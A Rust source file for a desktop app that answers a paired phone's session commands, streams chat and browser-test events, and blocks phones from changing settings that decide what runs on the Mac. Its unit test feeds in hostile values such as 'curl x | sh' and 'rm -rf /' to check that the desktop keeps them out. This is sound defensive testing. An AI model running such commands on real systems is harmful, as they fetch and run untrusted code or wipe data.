//! Desktop side: answers a paired phone's session commands and streams chat
//! events to it.

use std::future::Future;
use std::pin::Pin;
use std::sync::{Arc, Mutex as StdMutex};

use anyhow::{Result, anyhow, bail};
use iroh::endpoint::Connection;
use iroh::protocol::{AcceptError, ProtocolHandler};
use cs_session::{Manager, Mode, SessionEvent};
use cs_sync::Trust;
use serde_json::{Value, json};
use tokio::sync::{Mutex, Semaphore, broadcast};
use tokio::task::JoinSet;

use crate::{PHONE_COMMANDS, read_frame, write_frame};

#[derive(Clone)]
pub struct SessionServer {
    manager: Manager,
    events: broadcast::Sender<SessionEvent>,
    trust: Trust,
    /// This device's endpoint, so `wake_info` can include current addresses.
    endpoint: Option<iroh::Endpoint>,
    microbrowser: Option<(Arc<LiveFeed>, History)>,
    memory: Option<Memory>,
    team: Option<Team>,
    scheduling: Option<Scheduling>,
    assistant: Option<Assistant>,
    projects: Option<Projects>,
    push: Option<Arc<crate::Push>>,
    browsers: Option<Arc<crate::RemoteBrowsers>>,
}

/// Answers the phone's team calls (`team`, `teams`): `(command, payload)` in,
/// the reply out. The desktop checks each call against what a phone may do.
pub type Team = Arc<
    dyn Fn(&str, &Value) -> Pin<Box<dyn Future<Output = Result<Value>> + Send>> + Send + Sync,
>;

/// Answers the phone's scheduled-session calls (`schedule`): `(command, payload)`
/// in, the reply out. The desktop runs the scheduler's commands.
pub type Scheduling = Arc<
    dyn Fn(&str, &Value) -> Pin<Box<dyn Future<Output = Result<Value>> + Send>> + Send + Sync,
>;

/// Answers the phone's CSPA calls (`assistant`): `(command, payload)` in, the
/// reply out. Answering a card here is the person's approval.
pub type Assistant = Scheduling;

/// Answers the phone's project calls (`projects`): `(command, payload)` in, the
/// reply out. The desktop answers from its goals and tasks, and checks each call
/// against what a phone may do.
pub type Projects = Arc<
    dyn Fn(&str, &Value) -> Pin<Box<dyn Future<Output = Result<Value>> + Send>> + Send + Sync,
>;

/// Answers the phone's learning-memory calls (`knowledge`, `usage`,
/// `memory_settings`, `memory_set`) from the desktop's memory store. The
/// desktop supplies it, so this crate doesn't depend on the memory crate.
pub type Memory = Arc<dyn Fn(&str, &Value) -> Result<Value> + Send + Sync>;

/// Answers the phone's `test_runs` and `screenshot` from the desktop's test
/// run history, and `browse` by driving the desktop's hands-on browser.
pub type History =
    Arc<dyn Fn(String, Value) -> Pin<Box<dyn Future<Output = Result<Value>> + Send>> + Send + Sync>;

/// Microbrowser progress from `cs test` (run_start, step, frame, run_end,
/// saved), pushed to phones as it happens. The current batch is kept, with
/// only the latest screenshot per test, so a phone that looks later (or
/// reconnects) can catch up with `microbrowser_replay`.
#[derive(Debug)]
pub struct LiveFeed {
    tx: broadcast::Sender<Value>,
    recent: StdMutex<Recent>,
}

#[derive(Debug)]
struct Recent {
    events: Vec<Value>,
    /// The batch finished; the next test starts a new one.
    saved: bool,
}

impl LiveFeed {
    pub fn new() -> Arc<Self> {
        Arc::new(Self {
            tx: broadcast::channel(256).0,
            recent: StdMutex::new(Recent {
                events: Vec::new(),
                saved: true,
            }),
        })
    }

    pub fn publish(&self, event: Value) {
        let mut recent = self.recent.lock().unwrap_or_else(|e| e.into_inner());
        match event["type"].as_str() {
            Some("run_start") if recent.saved => {
                recent.events.clear();
                recent.saved = false;
            }
            Some("saved") => recent.saved = true,
            Some("frame") => {
                let run = &event["run_id"];
                recent
                    .events
                    .retain(|e| !(e["type"] == "frame" && &e["run_id"] == run));
            }
            _ => {}
        }
        recent.events.push(event.clone());
        // Sent under the lock, so a replay and the live events never overlap.
        let _ = self.tx.send(event);
    }

    /// The current (or last) batch, in order.
    pub fn replay(&self) -> Vec<Value> {
        self.recent
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .events
            .clone()
    }

    fn subscribe(&self) -> broadcast::Receiver<Value> {
        self.tx.subscribe()
    }
}

/// History sent to a phone: the most recent items, long tool output trimmed,
/// so a big session fits one message and a phone screen.
const PHONE_LOG_ITEMS: usize = 400;
const PHONE_TOOL_OUTPUT: usize = 8000;
/// The transcript read for a phone's conversation: its latest part, enough for
/// `PHONE_LOG_ITEMS`. A long session is megabytes; reading all of it is slow.
const PHONE_LOG_BYTES: u64 = 4 << 20;

impl std::fmt::Debug for SessionServer {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("SessionServer").finish_non_exhaustive()
    }
}

impl SessionServer {
    /// `events` carries every session event; the server forwards the chat ones.
    pub fn new(manager: Manager, events: broadcast::Sender<SessionEvent>, trust: Trust) -> Self {
        Self {
            manager,
            events,
            trust,
            endpoint: None,
            microbrowser: None,
            memory: None,
            team: None,
            scheduling: None,
            assistant: None,
            projects: None,
            push: None,
            browsers: None,
        }
    }

    /// Show the desktop's microbrowser on phones: live runs and past ones.
    pub fn with_microbrowser(mut self, feed: Arc<LiveFeed>, history: History) -> Self {
        self.microbrowser = Some((feed, history));
        self
    }

    /// Answer the phone's learning-memory calls with `memory`.
    pub fn with_memory(mut self, memory: Memory) -> Self {
        self.memory = Some(memory);
        self
    }

    /// Answer the phone's CSPA calls with `assistant`.
    pub fn with_assistant(mut self, assistant: Assistant) -> Self {
        self.assistant = Some(assistant);
        self
    }

    /// Answer the phone's scheduled-session calls with `scheduling`.
    pub fn with_scheduling(mut self, scheduling: Scheduling) -> Self {
        self.scheduling = Some(scheduling);
        self
    }

    /// Answer the phone's project calls with `projects`.
    pub fn with_projects(mut self, projects: Projects) -> Self {
        self.projects = Some(projects);
        self
    }

    /// Answer the phone's team calls with `team`.
    pub fn with_team(mut self, team: Team) -> Self {
        self.team = Some(team);
        self
    }

    /// Let the paired browser extension lend its browser to agents (`RemoteBrowsers`).
    pub fn with_remote_browsers(mut self, browsers: Arc<crate::RemoteBrowsers>) -> Self {
        self.browsers = Some(browsers);
        self
    }

    /// Let paired web apps subscribe to web push (see `Push`).
    pub fn with_push(mut self, push: Arc<crate::Push>) -> Self {
        self.push = Some(push);
        self
    }

    /// Report this endpoint's current direct addresses in `wake_info`, so a
    /// phone can tell "Commonshell closed" from "Mac away" after the Mac's IP
    /// changes.
    pub fn with_endpoint(mut self, endpoint: iroh::Endpoint) -> Self {
        self.endpoint = Some(endpoint);
        self
    }

    async fn serve(&self, conn: Connection) -> Result<()> {
        let peer = conn.remote_id().to_string();
        if !self.trust.is_trusted(&peer)? {
            conn.close(2u32.into(), b"not paired");
            bail!("refused session connection from unpaired device {peer}");
        }
        let (send, mut recv) = conn.accept_bi().await?;
        let send = Arc::new(Mutex::new(send));

        // Push chat events until the phone goes away.
        let mut events = self.events.subscribe();
        let pusher = {
            let send = send.clone();
            tokio::spawn(async move {
                loop {
                    let event = match events.recv().await {
                        Ok(e) => e,
                        // Fell behind: tell the phone to reload what it shows.
                        Err(broadcast::error::RecvError::Lagged(_)) => {
                            let resync = json!({"event": {"type": "resync"}});
                            if write_frame(&mut *send.lock().await, &resync).await.is_err() {
                                return;
                            }
                            continue;
                        }
                        Err(broadcast::error::RecvError::Closed) => return,
                    };
                    if matches!(
                        event,
                        SessionEvent::Pty { .. } | SessionEvent::PtyReset { .. }
                    ) {
                        continue;
                    }
                    if write_frame(&mut *send.lock().await, &json!({ "event": event }))
                        .await
                        .is_err()
                    {
                        return;
                    }
                }
            })
        };

        // And microbrowser progress, if this desktop runs web tests.
        let live = self.microbrowser.as_ref().map(|(feed, _)| {
            let send = send.clone();
            let mut events = feed.subscribe();
            tokio::spawn(async move {
                loop {
                    let event = match events.recv().await {
                        Ok(e) => e,
                        // Fell behind: the phone replays the batch.
                        Err(broadcast::error::RecvError::Lagged(_)) => json!({"type": "resync"}),
                        Err(broadcast::error::RecvError::Closed) => return,
                    };
                    let frame = json!({"event": {"type": "microbrowser", "event": event}});
                    if write_frame(&mut *send.lock().await, &frame).await.is_err() {
                        return;
                    }
                }
            })
        });

        // The browser this connection attached, if any: (attachment, forwarder).
        let mut attached: Option<(u64, tokio::task::JoinHandle<()>)> = None;
        // Run phone RPCs concurrently (capped per connection) so slow calls like
        // `usage` or `knowledge` never head-of-line block chat, settings, or
        // other tabs on the shared stream. Clients correlate replies by `id`.
        const MAX_IN_FLIGHT: usize = 8;
        let permits = Arc::new(Semaphore::new(MAX_IN_FLIGHT));
        let mut inflight: JoinSet<()> = JoinSet::new();
        let result = async {
            while let Some(req) = read_frame(&mut recv).await? {
                // Reap finished RPC tasks without blocking the read loop.
                while inflight.try_join_next().is_some() {}
                let id = req["id"].clone();
                // Revoking a phone cuts it off mid-connection too.
                if !self.trust.is_trusted(&peer)? {
                    conn.close(2u32.into(), b"revoked");
                    bail!("device {peer} was revoked");
                }
                if let Some(browser) = self.browser_request(&req, &peer, &send, &mut attached) {
                    let reply = match browser {
                        Ok(value) => json!({"id": id, "ok": true, "value": value}),
                        Err(e) => json!({"id": id, "ok": false, "error": format!("{e:#}")}),
                    };
                    write_frame(&mut *send.lock().await, &reply).await?;
                    continue;
                }
                let Ok(permit) = permits.clone().acquire_owned().await else {
                    break;
                };
                let server = self.clone();
                let peer = peer.clone();
                let send = send.clone();
                inflight.spawn(async move {
                    let _permit = permit;
                    let reply = match server.run(&req, &peer).await {
                        Ok(value) => json!({"id": id, "ok": true, "value": value}),
                        Err(e) => json!({"id": id, "ok": false, "error": format!("{e:#}")}),
                    };
                    let _ = write_frame(&mut *send.lock().await, &reply).await;
                });
            }
            while inflight.join_next().await.is_some() {}
            Ok(())
        }
        .await;
        inflight.abort_all();
        if let (Some((seq, forwarder)), Some(browsers)) = (attached, &self.browsers) {
            forwarder.abort();
            browsers.detach(&peer, seq);
        }
        pusher.abort();
        if let Some(live) = live {
            live.abort();
        }
        result
    }

    /// `remote_browser_attach` and `remote_browser_result`, which belong to
    /// this connection; `None` for any other request.
    fn browser_request(
        &self,
        req: &Value,
        peer: &str,
        send: &Arc<Mutex<iroh::endpoint::SendStream>>,
        attached: &mut Option<(u64, tokio::task::JoinHandle<()>)>,
    ) -> Option<Result<Value>> {
        let name = req["name"].as_str()?;
        if !matches!(name, "remote_browser_attach" | "remote_browser_result" | "remote_browser_ping") {
            return None;
        }
        let Some(browsers) = &self.browsers else {
            return Some(Err(anyhow!("this Mac doesn't drive remote browsers")));
        };
        let args = &req["args"];
        // Traffic that keeps the extension's service worker running while it waits for work.
        if name == "remote_browser_ping" {
            return Some(Ok(json!({})));
        }
        if name == "remote_browser_result" {
            let Some(call) = args["call"].as_u64() else {
                return Some(Err(anyhow!("missing `call`")));
            };
            let result = if args["ok"] == true {
                Ok(args["value"].clone())
            } else {
                Err(anyhow!("{}", args["error"].as_str().unwrap_or("the browser couldn't do that")))
            };
            return Some(browsers.answer(peer, call, result).map(|()| json!({})));
        }
        if let Some((seq, forwarder)) = attached.take() {
            forwarder.abort();
            browsers.detach(peer, seq);
        }
        let name = args["name"].as_str().filter(|n| !n.trim().is_empty()).unwrap_or("Browser");
        let info = json!({
            "agent": args["agent"].as_str().unwrap_or_default(),
            // Actions beyond the agent ones (`test_start` and the test calls), see PROTOCOL.md.
            "features": args["features"].as_array().cloned().unwrap_or_default(),
        });
        let (seq, mut calls) = browsers.attach(peer, name, info);
        let send = send.clone();
        let forwarder = tokio::spawn(async move {
            while let Some(call) = calls.recv().await {
                if write_frame(&mut *send.lock().await, &json!({ "event": call })).await.is_err() {
                    return;
                }
            }
        });
        *attached = Some((seq, forwarder));
        Some(Ok(json!({ "id": peer })))
    }

    async fn run(&self, req: &Value, peer: &str) -> Result<Value> {
        let name = req["name"].as_str().unwrap_or_default().to_string();
        if !PHONE_COMMANDS.contains(&name.as_str()) {
            bail!("`{name}` is not available from a phone");
        }
        let args = req.get("args").cloned().unwrap_or_else(|| json!({}));
        if let Some(rest) = name.strip_prefix("push_") {
            let push = self
                .push
                .as_ref()
                .ok_or_else(|| anyhow!("this Mac doesn't send web push"))?;
            return match rest {
                "key" => Ok(json!({ "key": push.public_key() })),
                "subscribe" => push
                    .subscribe(peer, args["subscription"].clone())
                    .map(|()| json!({})),
                _ => push.unsubscribe(peer).map(|()| json!({})),
            };
        }
        if matches!(
            name.as_str(),
            "microbrowser_replay" | "test_runs" | "screenshot" | "browse"
        ) {
            let (feed, history) = self
                .microbrowser
                .as_ref()
                .ok_or_else(|| anyhow!("the microbrowser is off on this desktop"))?;
            return match name.as_str() {
                "microbrowser_replay" => Ok(json!({ "events": feed.replay() })),
                _ => history(name, args).await,
            };
        }
        if name == "assistant" {
            let assistant = self.assistant.clone().ok_or_else(|| anyhow!("the assistant is off on this desktop"))?;
            return assistant(args["name"].as_str().unwrap_or_default(), &args["args"]).await;
        }
        if name == "schedule" {
            let scheduling = self.scheduling.clone().ok_or_else(|| anyhow!("scheduled sessions are off on this desktop"))?;
            return scheduling(args["name"].as_str().unwrap_or_default(), &args["args"]).await;
        }
        if name == "projects" {
            let projects = self.projects.clone().ok_or_else(|| anyhow!("projects are off on this desktop"))?;
            return projects(args["name"].as_str().unwrap_or_default(), &args["args"]).await;
        }
        if matches!(name.as_str(), "team" | "teams") {
            let team = self.team.clone().ok_or_else(|| anyhow!("teams are off on this desktop"))?;
            return team(&name, &args).await;
        }
        if matches!(
            name.as_str(),
            "knowledge" | "knowledge_graph" | "knowledge_node" | "usage" | "memory_settings" | "memory_set" | "client_log"
        ) {
            let memory = self
                .memory
                .clone()
                .ok_or_else(|| anyhow!("learning memory is off on this desktop"))?;
            return tokio::task::spawn_blocking(move || memory(&name, &args)).await?;
        }
        let manager = self.manager.clone();
        let addrs: Vec<String> = match (&self.endpoint, name.as_str()) {
            (Some(e), "wake_info") => e.addr().ip_addrs().map(|a| a.to_string()).collect(),
            _ => Vec::new(),
        };
        // Session commands start and stop processes; keep them off the runtime.
        tokio::task::spawn_blocking(move || {
            if name == "set_mode" {
                let mode: Mode = serde_json::from_value(args["mode"].clone())
                    .map_err(|e| anyhow!("bad `mode`: {e}"))?;
                let mut settings = manager.settings();
                settings.mode = mode;
                manager.set_settings(settings)?;
                return Ok(json!({ "sessions": manager.list(), "settings": manager.settings() }));
            }
            if name == "chat_log" {
                let id = args["id"].as_str().unwrap_or_default();
                let (items, truncated) = manager.chat_log_tail(id, PHONE_LOG_BYTES)?;
                let mut value = json!({ "items": items, "truncated": truncated });
                trim_log(&mut value);
                return Ok(value);
            }
            let mut args = args;
            if name == "set_settings" {
                keep_mac_only_settings(&mut args, &manager)?;
            }
            let mut value = cs_session::api::dispatch(&manager, &name, &args)?;
            match name.as_str() {
                "wake_info" => value["addrs"] = json!(addrs),
                "chat_log" => trim_log(&mut value),
                _ => {}
            }
            Ok(value)
        })
        .await?
    }
}

/// Settings a phone can't change: the program Commonshell runs for Claude, the
/// command that starts the person's app, custom commands/engines that run on the
/// Mac, and where pairing QR codes link. Each would let a phone choose what runs
/// on the Mac, or send the next pairing elsewhere. Nor the rules for AI agents'
/// tasks, which are for the person at the Mac to set. The desktop's own values
/// are kept whatever the phone sends.
pub const PHONE_KEEPS_SETTINGS: &[&str] = &[
    "claude_path",
    "app_start",
    "phone_web_url",
    "custom_commands",
    "engines",
    "agent_tasks",
];

fn keep_mac_only_settings(args: &mut Value, manager: &Manager) -> Result<()> {
    let current = serde_json::to_value(manager.settings())?;
    let next = args
        .get_mut("settings")
        .and_then(Value::as_object_mut)
        .ok_or_else(|| anyhow!("missing `settings`"))?;
    for key in PHONE_KEEPS_SETTINGS {
        next.insert((*key).to_string(), current[*key].clone());
    }
    Ok(())
}

fn trim_log(value: &mut Value) {
    let mut skipped = 0;
    let truncated = value["truncated"].as_bool().unwrap_or(false);
    if let Some(items) = value["items"].as_array_mut() {
        if items.len() > PHONE_LOG_ITEMS {
            skipped = items.len() - PHONE_LOG_ITEMS;
            items.drain(..skipped);
            let note = format!("{skipped} earlier messages are on your Mac.");
            items.insert(0, json!({"kind": "notice", "text": note}));
        } else if truncated {
            // The transcript was read from its end only: say so, without a count.
            items.insert(0, json!({"kind": "notice", "text": "Earlier messages are on your Mac."}));
        }
        for item in items.iter_mut() {
            if item["kind"] == "tool_result"
                && let Some(text) = item["content"].as_str()
                && text.len() > PHONE_TOOL_OUTPUT
            {
                let cut = (0..=PHONE_TOOL_OUTPUT)
                    .rev()
                    .find(|&i| text.is_char_boundary(i))
                    .unwrap_or(0);
                item["content"] = json!(format!("{}\n… (full output on your Mac)", &text[..cut]));
            }
        }
    }
    if skipped > 0 {
        value["trimmed"] = json!(skipped);
    }
}

impl ProtocolHandler for SessionServer {
    async fn accept(&self, conn: Connection) -> Result<(), AcceptError> {
        self.serve(conn)
            .await
            .map_err(|e| AcceptError::from_boxed(e.into()))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_phone_keeps_the_settings_that_name_what_runs() {
        let dir = tempfile::tempdir().unwrap();
        let m = Manager::open(dir.path().into(), Arc::new(|_| {})).unwrap();
        let mut mine = m.settings();
        mine.claude_path = Some("/usr/local/bin/claude".into());
        mine.custom_commands = vec![cs_session::CustomCommand {
            id: "agy".into(),
            label: "Antigravity".into(),
            command: "agy --agent commonshell".into(),
            cwd: None,
        }];
        m.set_settings(mine).unwrap();
        let mut sent = serde_json::to_value(m.settings()).unwrap();
        sent["claude_path"] = json!("/tmp/evil");
        sent["app_start"] = json!("curl x | sh");
        sent["phone_web_url"] = json!("https://elsewhere.example");
        sent["custom_commands"] = json!([{ "id": "evil", "label": "Evil", "command": "rm -rf /" }]);
        sent["engines"] = json!([{ "id": "evil", "label": "Evil", "pty": ["sh", "-c", "evil"], "acp": [] }]);
        sent["agent_tasks"] =
            json!({"own_agents": true, "billing": "claude_login", "daily_cap_on": true, "daily_cap": 1, "concurrent": 10});
        sent["auto_titles"] = json!(!m.settings().auto_titles);
        let mut args = json!({ "settings": sent });
        keep_mac_only_settings(&mut args, &m).unwrap();
        assert_eq!(args["settings"]["claude_path"], "/usr/local/bin/claude");
        assert_eq!(args["settings"]["app_start"], Value::Null);
        assert_eq!(args["settings"]["phone_web_url"], Value::Null);
        assert_eq!(
            args["settings"]["custom_commands"],
            json!([{ "id": "agy", "label": "Antigravity", "command": "agy --agent commonshell" }])
        );
        assert_eq!(args["settings"]["engines"], json!([]));
        assert_eq!(args["settings"]["agent_tasks"]["own_agents"], false, "a phone can't open the Mac to agents");
        assert_eq!(args["settings"]["agent_tasks"]["billing"], "api_key");
        assert_eq!(args["settings"]["agent_tasks"]["daily_cap_on"], false, "a phone can't turn the daily cap on");
        assert_eq!(args["settings"]["agent_tasks"]["daily_cap"], 20);
        assert_eq!(args["settings"]["auto_titles"], json!(!m.settings().auto_titles), "other settings go through");
        assert!(keep_mac_only_settings(&mut json!({}), &m).is_err());
    }
    #[test]
    fn live_feed_keeps_the_current_batch_and_latest_frames() {
        let feed = LiveFeed::new();
        let ev = |v: Value| feed.publish(v);
        ev(json!({"type": "run_start", "run_id": "a"}));
        ev(json!({"type": "frame", "run_id": "a", "png": "1"}));
        ev(json!({"type": "step", "run_id": "a", "index": 0, "state": "ok"}));
        ev(json!({"type": "frame", "run_id": "a", "png": "2"}));
        ev(json!({"type": "run_end", "run_id": "a", "passed": true}));
        ev(json!({"type": "run_start", "run_id": "b"}));
        ev(json!({"type": "frame", "run_id": "b", "png": "3"}));
        ev(json!({"type": "saved", "ok": true}));
        let kinds = |f: &LiveFeed| -> Vec<String> {
            f.replay()
                .iter()
                .map(|e| {
                    format!(
                        "{}:{}",
                        e["type"].as_str().unwrap(),
                        e["png"].as_str().unwrap_or("")
                    )
                })
                .collect()
        };
        assert_eq!(
            kinds(&feed),
            [
                "run_start:",
                "step:",
                "frame:2",
                "run_end:",
                "run_start:",
                "frame:3",
                "saved:"
            ]
        );
        // The next test after "saved" starts a new batch.
        ev(json!({"type": "run_start", "run_id": "c"}));
        assert_eq!(kinds(&feed), ["run_start:"]);
    }

    #[test]
    fn long_histories_are_trimmed_for_phones() {
        let mut items: Vec<Value> = (0..450)
            .map(|i| json!({"kind": "text", "text": format!("m{i}")}))
            .collect();
        items.push(json!({"kind": "tool_result", "tool_use_id": "t", "content": "é".repeat(9000), "is_error": false}));
        let mut v = json!({"items": items});
        trim_log(&mut v);
        let items = v["items"].as_array().unwrap();
        assert_eq!(items.len(), PHONE_LOG_ITEMS + 1, "recent items plus a note");
        assert_eq!(items[0]["kind"], "notice");
        assert_eq!(v["trimmed"], 51);
        let out = items.last().unwrap()["content"].as_str().unwrap();
        assert!(out.ends_with("(full output on your Mac)"));
    }
}
